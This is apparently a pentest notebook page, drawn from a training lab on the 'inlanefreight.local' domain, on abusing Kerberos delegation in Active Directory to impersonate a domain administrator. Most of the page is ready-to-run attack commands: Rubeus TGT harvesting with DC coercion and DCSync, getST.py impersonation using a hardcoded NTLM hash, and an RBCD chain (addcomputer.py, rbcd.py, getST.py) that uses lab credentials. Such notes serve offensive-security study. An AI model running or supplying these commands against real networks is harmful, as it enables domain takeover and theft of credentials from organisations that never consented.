# 14 — Kerberos Delegation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** An account/computer can act on behalf of users — Unconstrained, Constrained, or Resource-Based (RBCD). Each is an impersonation path, often straight to DA.
>
> **FLOW:** IDENTIFY TYPE → MEET PRECONDITION → IMPERSONATE (S4U) → SERVICE TICKET AS TARGET
>
> **PRIMARY CHECKS:** `Get-DomainComputer -Unconstrained` · `-TrustedToAuth` · `msDS-AllowedToActOnBehalfOfOtherIdentity`
>
> **GOAL:** Abuse a delegation misconfig to impersonate a privileged user (e.g. `administrator`) to a target service.

## WHEN
BloodHound/PowerView enum on `inlanefreight.local` flags a delegation attribute on a computer or service account.

## CHECK
```powershell
# Unconstrained (TRUSTED_FOR_DELEGATION)
Get-DomainComputer -Unconstrained | select name
# Constrained (has msDS-AllowedToDelegateTo)
Get-DomainComputer -TrustedToAuth | select name,msds-allowedtodelegateto
Get-DomainUser     -TrustedToAuth | select name,msds-allowedtodelegateto
# RBCD — can we write msDS-AllowedToActOnBehalfOfOtherIdentity on the target?
```

## COMMAND
```text
# ── UNCONSTRAINED ── compromise the host, then capture any TGT that lands
Rubeus.exe monitor /interval:5 /nowrap          # harvest TGTs as users/DCs auth in
# Coerce a DC to authenticate to you (PrinterBug / PetitPotam) → capture DC machine TGT → DCSync
```
```bash
# ── CONSTRAINED ── you control svc account with msDS-AllowedToDelegateTo
getST.py -spn cifs/ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL -impersonate administrator \
  -hashes :2b576acbe6bcfda7294d6bd18041b8fe INLANEFREIGHT.LOCAL/svc_sql
```
```bash
# ── RBCD ── you have write over the target computer object
# 1. Create a computer account you control
addcomputer.py -computer-name 'EVILPC$' -computer-pass 'Evil123!' INLANEFREIGHT.LOCAL/forend:Klmcargo2
# 2. Point the target's RBCD at EVILPC$
rbcd.py -delegate-from 'EVILPC$' -delegate-to 'ACADEMY-EA-MS01$' -action write \
  INLANEFREIGHT.LOCAL/forend:Klmcargo2
# 3. Impersonate via S4U
getST.py -spn cifs/ACADEMY-EA-MS01.INLANEFREIGHT.LOCAL -impersonate administrator \
  INLANEFREIGHT.LOCAL/'EVILPC$':'Evil123!'
```

## OUTPUT
A service ticket **as the impersonated (privileged) user** for the chosen SPN — inject with `/ptt` (Windows) or `export KRB5CCNAME=administrator.ccache` (Linux) and use directly.

## NEXT
- Got `cifs/DC` as `administrator` → [[🔄 20_DCSync]] or [[🪟 06_Windows_Credentials]]
- Unconstrained + DC coercion → DC machine TGT → full compromise

## ALTERNATIVE
> [!WARNING]
> **S4U2Self → S4U2Proxy** is the engine behind constrained/RBCD. If the account you impersonate is in `Protected Users` or marked "sensitive and cannot be delegated", it fails — pick another admin. Linux impacket needs `KRB5CCNAME` set and **FQDN** SPNs.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[📜 13_ACL_Abuse]] · [[🎟️ 14_Pass_The_Ticket]]
